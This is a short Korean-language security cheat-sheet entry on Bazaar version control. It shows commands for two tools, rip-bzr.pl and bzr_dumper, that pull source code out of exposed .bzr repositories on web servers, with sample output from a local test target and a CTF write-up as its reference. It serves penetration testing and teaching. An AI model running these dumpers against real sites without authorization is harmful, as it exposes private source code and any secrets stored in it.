# Bazaar

> Bazaar(bzr)는 프로젝트의 변경 이력을 추적하고 다른 사람과 원활하게 협업할 수 있도록 지원하는 무료 분산 버전 관리 시스템(DVCS)입니다. Canonical이 개발한 Bazaar는 개인 개발자부터 대규모 팀까지 폭넓게 사용할 수 있도록 편의성, 유연한 작업 흐름, 다양한 기능에 중점을 두었습니다.

## Summary

* [Tools](#tools)
    * [rip-bzr.pl](#rip-bzrpl)
    * [bzr_dumper](#bzr_dumper)
* [References](#references)

## Tools

### rip-bzr.pl

* [kost/dvcs-ripper/rip-bzr.pl](https://raw.githubusercontent.com/kost/dvcs-ripper/master/rip-bzr.pl)

    ```powershell
    docker run --rm -it -v /path/to/host/work:/work:rw k0st/alpine-dvcs-ripper rip-bzr.pl -v -u
    ```

### bzr_dumper

* [SeahunOh/bzr_dumper](https://github.com/SeahunOh/bzr_dumper)

```powershell
python3 dumper.py -u "http://127.0.0.1:5000/" -o source
Created a standalone tree (format: 2a)
[!] Target : http://127.0.0.1:5000/
[+] Start.
[+] GET repository/pack-names
[+] GET README
[+] GET checkout/dirstate
[+] GET checkout/views
[+] GET branch/branch.conf
[+] GET branch/format
[+] GET branch/last-revision
[+] GET branch/tag
[+] GET b'154411f0f33adc3ff8cfb3d34209cbd1'
[*] Finish
```

```powershell
bzr revert
 N  application.py
 N  database.py
 N  static/
```

## References

* [STEM CTF Cyber Challenge 2019 – My First Blog - m3ssap0 / zuzzur3ll0n1 - March 2, 2019](https://web.archive.org/web/20200926122213/https://ctftime.org/writeup/13380)
